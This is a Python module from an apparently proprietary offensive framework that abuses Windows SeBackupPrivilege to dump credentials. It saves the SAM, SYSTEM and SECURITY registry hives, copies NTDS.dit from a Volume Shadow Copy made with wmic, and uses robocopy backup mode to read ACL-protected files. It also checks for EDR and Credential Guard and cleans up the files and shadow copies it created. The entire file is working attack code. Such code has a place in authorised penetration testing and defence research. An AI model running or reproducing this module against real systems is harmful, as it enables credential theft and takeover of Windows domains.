"""
winxploit.modules.escalation.token.sebackup - SeBackupPrivilege Abuse
======================================================================

Abuses **SeBackupPrivilege** to read protected files using backup
semantics.  The primary use-cases are:

1. **SAM/SYSTEM/SECURITY hive extraction** -- saves the three registry
   hives needed for offline credential extraction (``secretsdump.py``,
   ``mimikatz``, etc.).
2. **NTDS.dit extraction** -- on a Domain Controller, creates a Volume
   Shadow Copy and copies the NTDS database for offline cracking.
3. **Custom file read** -- copies any ACL-protected file using backup
   semantics.

The ``reg save`` commands use the ``/y`` flag to overwrite any existing
file at the output path, and the module records all created files as
artifacts for cleanup tracking.

Prerequisites:
    SeBackupPrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1003.002 (OS Credential Dumping: Security Account Manager)
               T1003.003 (OS Credential Dumping: NTDS)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_credential_guard,
    check_edr_presence,
)
from winxploit.utils.locale import parse_sc_query, parse_whoami_priv

logger = logging.getLogger(__name__)


class SeBackupAbuse(BaseModule):
    """Abuse SeBackupPrivilege to extract registry hives (SAM, SYSTEM,
    SECURITY) or NTDS.dit for offline credential harvesting.

    The module operates in three modes:

    - ``sam``   -- Extract SAM, SYSTEM, and SECURITY hives via ``reg save``.
    - ``ntds``  -- Create a Volume Shadow Copy and copy NTDS.dit + SYSTEM hive.
    - ``custom``-- Copy a specific file using backup semantics.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/sebackup"
    description = (
        "Abuse SeBackupPrivilege to extract SAM/SYSTEM/SECURITY hives "
        "or NTDS.dit for offline credential extraction"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1003/002/",
        "https://attack.mitre.org/techniques/T1003/003/",
        "https://github.com/gtworek/Priv2Admin",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/sebackupprivilege",
    ]
    mitre_attack = ["T1003.002", "T1003.003"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeBackupPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry hive files on disk",
        "Process creation (reg.exe, wmic.exe, copy)",
        "Volume Shadow Copy creation (NTDS mode)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Track created files for cleanup
    _created_files: list[str]
    _shadow_copy_id: str | None

    def __init__(self) -> None:
        self._created_files = []
        self._shadow_copy_id = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET",
            description="Extraction target: sam, ntds, or custom",
            option_type=OptionType.ENUM,
            required=True,
            default="sam",
            choices=["sam", "ntds", "custom"],
        )
        self.register_option(
            name="CUSTOM_PATH",
            description="File path when TARGET=custom",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="OUTPUT_DIR",
            description="Directory to save extracted files",
            option_type=OptionType.PATH,
            required=True,
            default="C:\\Windows\\Temp",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeBackupPrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privs = parse_whoami_priv(stdout)
            backup_priv = next(
                (p for p in privs if p.name == "SeBackupPrivilege"), None
            )
            if backup_priv is None:
                return CheckResult.not_vulnerable(
                    details="SeBackupPrivilege is not present in the current token",
                )
            if not backup_priv.enabled:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeBackupPrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            target = self.get_option("TARGET")
            if target == "ntds":
                # Check if this is a Domain Controller via WMI
                is_dc = await self._check_is_dc_wmi(session)
                # Fallback: check for NTDS service if WMI failed
                if not is_dc:
                    is_dc = await self._check_is_dc_ntds_service(session)
                if not is_dc:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.6,
                        details=(
                            "SeBackupPrivilege is Enabled but this host "
                            "does not appear to be a Domain Controller "
                            "(NTDS.dit extraction requires a DC)"
                        ),
                    )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details="SeBackupPrivilege is Enabled",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Extract registry hives or NTDS.dit using backup semantics."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        self._created_files = []
        self._shadow_copy_id = None

        output_lines.append("=" * 70)
        output_lines.append("  SeBackupPrivilege Abuse -- Credential Extraction")
        output_lines.append("=" * 70)
        output_lines.append("")

        target = self.get_option("TARGET")
        output_dir = self.get_option("OUTPUT_DIR").rstrip("\\")
        custom_path = self.get_option("CUSTOM_PATH")
        extracted_files: list[dict[str, str]] = []

        try:
            # Verify privilege
            output_lines.append("[*] Verifying SeBackupPrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            privs = parse_whoami_priv(stdout)
            backup_priv = next(
                (p for p in privs if p.name == "SeBackupPrivilege"), None
            )
            if backup_priv is None or not backup_priv.enabled:
                state_desc = (
                    "not present" if backup_priv is None else "present but Disabled"
                )
                return ModuleResult.failure(
                    error=f"SeBackupPrivilege is not enabled ({state_desc})",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeBackupPrivilege is Enabled")
            output_lines.append("")

            # Ensure output directory exists
            output_lines.append(f"[*] Output directory: {output_dir}")
            await self._exec(session, f'mkdir "{output_dir}" 2>nul')
            output_lines.append("")

            if target == "sam":
                extracted_files, extract_artifacts = await self._extract_sam_hives(
                    session, output_dir, output_lines
                )
                artifacts.extend(extract_artifacts)

            elif target == "ntds":
                extracted_files, extract_artifacts = await self._extract_ntds(
                    session, output_dir, output_lines
                )
                artifacts.extend(extract_artifacts)

            elif target == "custom":
                if not custom_path:
                    return ModuleResult.failure(
                        error="CUSTOM_PATH is required when TARGET=custom",
                        output="\n".join(output_lines),
                    )
                extracted_files, extract_artifacts = await self._extract_custom(
                    session, custom_path, output_dir, output_lines
                )
                artifacts.extend(extract_artifacts)

            if not extracted_files:
                return ModuleResult.failure(
                    error="No files were successfully extracted",
                    output="\n".join(output_lines),
                )

            # Summary
            output_lines.append("")
            output_lines.append("[+] Extracted files:")
            for f in extracted_files:
                output_lines.append(f"    {f['path']} ({f['type']})")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeBackupAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  EXTRACTION COMPLETE")
        output_lines.append("=" * 70)

        mitre = ["T1003.002"]
        if target == "ntds":
            mitre.append("T1003.003")

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeBackupPrivilege",
                "target_mode": target,
                "output_dir": output_dir,
                "extracted_files": extracted_files,
                "shadow_copy_id": self._shadow_copy_id,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=mitre,
            next_recommended=[
                "harvest/hives/sam_system",
                "harvest/ntds/copy",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove extracted files and Volume Shadow Copies."""
        success = True

        for fpath in self._created_files:
            _, _, rc = await self._exec(session, f'del /f /q "{fpath}"')
            if rc != 0:
                success = False

        if self._shadow_copy_id:
            _, _, rc = await self._exec(
                session,
                f'vssadmin delete shadows /shadow="{self._shadow_copy_id}" /quiet',
            )
            if rc != 0:
                success = False

        return success

    # ======================================================================
    # Extraction methods
    # ======================================================================

    async def _extract_sam_hives(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
    ) -> tuple[list[dict[str, str]], list[Artifact]]:
        """Extract SAM, SYSTEM, and SECURITY registry hives."""
        hives = [
            ("SAM", "HKLM\\SAM"),
            ("SYSTEM", "HKLM\\SYSTEM"),
            ("SECURITY", "HKLM\\SECURITY"),
        ]
        extracted: list[dict[str, str]] = []
        artifacts: list[Artifact] = []

        for hive_name, hive_key in hives:
            out_path = f"{output_dir}\\{hive_name}"
            output_lines.append(f"[*] Saving {hive_name} hive to {out_path} ...")

            stdout, stderr, rc = await self._exec(
                session, f'reg save {hive_key} "{out_path}" /y'
            )

            if rc == 0:
                # Verify extracted file exists and has non-zero size
                verified = await self._verify_file_exists(session, out_path)
                if verified:
                    output_lines.append(
                        f"[+] {hive_name} hive saved successfully (verified)"
                    )
                    extracted.append({"path": out_path, "type": hive_name})
                    self._created_files.append(out_path)
                    artifacts.append(
                        Artifact(
                            artifact_type=ArtifactType.FILE,
                            path=out_path,
                            action=ArtifactAction.CREATED,
                            cleanup_command=f'del /f /q "{out_path}"',
                            description=f"{hive_name} registry hive dump",
                        )
                    )
                else:
                    output_lines.append(
                        f"[-] {hive_name}: reg save returned success but "
                        "file is missing or empty"
                    )
            else:
                output_lines.append(
                    f"[-] Failed to save {hive_name}: "
                    f"{stderr.strip() or stdout.strip()}"
                )

        return extracted, artifacts

    async def _extract_ntds(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
    ) -> tuple[list[dict[str, str]], list[Artifact]]:
        """Extract NTDS.dit via Volume Shadow Copy and SYSTEM hive."""
        extracted: list[dict[str, str]] = []
        artifacts: list[Artifact] = []

        # Create Volume Shadow Copy
        output_lines.append("[*] Creating Volume Shadow Copy ...")
        stdout, stderr, rc = await self._exec(
            session,
            "wmic shadowcopy call create Volume='C:\\'",
        )

        if rc != 0:
            output_lines.append(
                f"[-] Volume Shadow Copy creation failed: "
                f"{stderr.strip() or stdout.strip()}"
            )
            return extracted, artifacts

        output_lines.append("[+] Volume Shadow Copy created")

        # Get the shadow copy device path
        output_lines.append("[*] Enumerating shadow copies ...")
        stdout, _, rc = await self._exec(
            session,
            'wmic shadowcopy get DeviceObject,ID /format:list',
        )

        shadow_device = None
        shadow_id = None
        if stdout:
            # Parse all DeviceObject and ID pairs; take the last one
            current_device = None
            current_id = None
            for line in stdout.splitlines():
                line = line.strip()
                if line.startswith("DeviceObject="):
                    current_device = line.split("=", 1)[1].strip()
                elif line.startswith("ID="):
                    current_id = line.split("=", 1)[1].strip()
                    if current_device:
                        shadow_device = current_device
                        shadow_id = current_id

        if not shadow_device:
            output_lines.append("[-] Could not resolve shadow copy device path")
            return extracted, artifacts

        self._shadow_copy_id = shadow_id
        output_lines.append(f"[+] Shadow device: {shadow_device}")

        # Copy NTDS.dit from the shadow copy
        ntds_src = f"{shadow_device}\\Windows\\NTDS\\NTDS.dit"
        ntds_dst = f"{output_dir}\\NTDS.dit"
        output_lines.append("[*] Copying NTDS.dit from shadow copy ...")

        stdout, stderr, rc = await self._exec(
            session, f'copy "{ntds_src}" "{ntds_dst}" /y'
        )

        if rc == 0:
            output_lines.append("[+] NTDS.dit copied successfully")
            extracted.append({"path": ntds_dst, "type": "NTDS.dit"})
            self._created_files.append(ntds_dst)
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=ntds_dst,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{ntds_dst}"',
                    description="NTDS.dit database copy from VSS",
                )
            )
        else:
            output_lines.append(
                f"[-] NTDS.dit copy failed: {stderr.strip() or stdout.strip()}"
            )

        # Also extract SYSTEM hive (needed for decryption)
        sys_path = f"{output_dir}\\SYSTEM"
        output_lines.append("[*] Saving SYSTEM hive ...")
        stdout, stderr, rc = await self._exec(
            session, f'reg save HKLM\\SYSTEM "{sys_path}" /y'
        )
        if rc == 0:
            output_lines.append("[+] SYSTEM hive saved")
            extracted.append({"path": sys_path, "type": "SYSTEM"})
            self._created_files.append(sys_path)
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=sys_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{sys_path}"',
                    description="SYSTEM registry hive dump",
                )
            )
        else:
            output_lines.append(
                f"[-] SYSTEM hive save failed: "
                f"{stderr.strip() or stdout.strip()}"
            )

        return extracted, artifacts

    async def _extract_custom(
        self,
        session: Any,
        source_path: str,
        output_dir: str,
        output_lines: list[str],
    ) -> tuple[list[dict[str, str]], list[Artifact]]:
        """Copy a specific file using backup semantics."""
        extracted: list[dict[str, str]] = []
        artifacts: list[Artifact] = []

        # Derive filename from source path
        filename = source_path.rsplit("\\", 1)[-1] if "\\" in source_path else source_path
        dst_path = f"{output_dir}\\{filename}"

        output_lines.append(f"[*] Copying '{source_path}' to '{dst_path}' ...")

        # Use robocopy with /B (backup mode) for ACL bypass
        src_dir = source_path.rsplit("\\", 1)[0] if "\\" in source_path else "."
        stdout, stderr, rc = await self._exec(
            session,
            f'robocopy "{src_dir}" "{output_dir}" "{filename}" /B /COPY:DAT /R:1 /W:1',
        )

        # robocopy returns 0-7 for success, 8+ for failure
        if rc <= 7:
            output_lines.append(f"[+] File copied successfully to {dst_path}")
            extracted.append({"path": dst_path, "type": "custom"})
            self._created_files.append(dst_path)
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=dst_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{dst_path}"',
                    description=f"Custom file copy: {source_path}",
                )
            )
        else:
            output_lines.append(
                f"[-] Copy failed (robocopy rc={rc}): "
                f"{stderr.strip() or stdout.strip()}"
            )

        return extracted, artifacts

    # ======================================================================
    # Helpers
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR and credential protections that may interfere
        with registry hive extraction or NTDS operations."""
        warnings: list[str] = []

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)} -- "
                    "reg save of SAM/SYSTEM/SECURITY hives and VSS "
                    "operations are commonly blocked or alerted on"
                )
        except Exception as exc:
            logger.debug("EDR pre-flight check failed: %s", exc)

        try:
            cred_guard, lsa_ppl = await check_credential_guard(session)
            if cred_guard:
                warnings.append(
                    "Credential Guard is ACTIVE -- credentials extracted "
                    "from registry hives may be protected / unusable"
                )
            if lsa_ppl:
                warnings.append(
                    "LSA PPL (RunAsPPL) is ACTIVE -- this may affect "
                    "the value of extracted credentials"
                )
        except Exception as exc:
            logger.debug("Credential Guard pre-flight check failed: %s", exc)

        return warnings

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_is_dc_wmi(self, session: Any) -> bool:
        """Check if the host is a Domain Controller via WMI DomainRole."""
        try:
            stdout_dc, _, _ = await self._exec(
                session,
                "wmic computersystem get DomainRole /format:list",
            )
            if stdout_dc:
                for line in stdout_dc.splitlines():
                    if "DomainRole=" in line:
                        role = line.split("=", 1)[1].strip()
                        if role in ("4", "5"):
                            return True
        except Exception as exc:
            logger.debug("WMI DC detection failed: %s", exc)
        return False

    async def _check_is_dc_ntds_service(self, session: Any) -> bool:
        """Fallback DC detection: check for the NTDS service via sc query.

        This works on Server Core and minimal installations where WMI
        may not be available.
        """
        try:
            stdout, _, rc = await self._exec(session, "sc query NTDS")
            if rc == 0 and stdout:
                services = parse_sc_query(stdout)
                for svc in services:
                    if svc.name.upper() == "NTDS":
                        return True
                # Also check raw output for the service name in case
                # parse_sc_query missed it due to locale differences
                if "NTDS" in stdout.upper() and "STATE" in stdout.upper():
                    return True
        except Exception as exc:
            logger.debug("NTDS service DC detection failed: %s", exc)
        return False

    async def _verify_file_exists(
        self, session: Any, file_path: str
    ) -> bool:
        """Verify that a file exists on target and has non-zero size.

        Uses ``dir`` to check existence and size rather than relying
        solely on the return code of the extraction command.
        """
        try:
            stdout, _, rc = await self._exec(
                session, f'dir /a "{file_path}" 2>nul'
            )
            if rc != 0 or not stdout:
                return False
            # ``dir`` output contains the file size; check it's not 0
            # Lines like: "01/15/2026  10:30 AM        16,384 SAM"
            for line in stdout.splitlines():
                stripped = line.strip()
                # Skip header/footer lines
                if not stripped or "Dir(s)" in stripped or "File(s)" in stripped:
                    continue
                if file_path.rsplit("\\", 1)[-1].upper() in stripped.upper():
                    # Found the file listing -- check it has a non-zero size
                    # The size is the number before the filename
                    import re as _re
                    size_match = _re.search(r"([\d,\.]+)\s+\S+\s*$", stripped)
                    if size_match:
                        size_str = size_match.group(1).replace(",", "").replace(".", "")
                        try:
                            return int(size_str) > 0
                        except ValueError:
                            pass
                    # File appears in listing, assume OK even if we
                    # couldn't parse the size
                    return True
            return False
        except Exception:
            # If we can't verify, assume extraction succeeded (it returned 0)
            return True
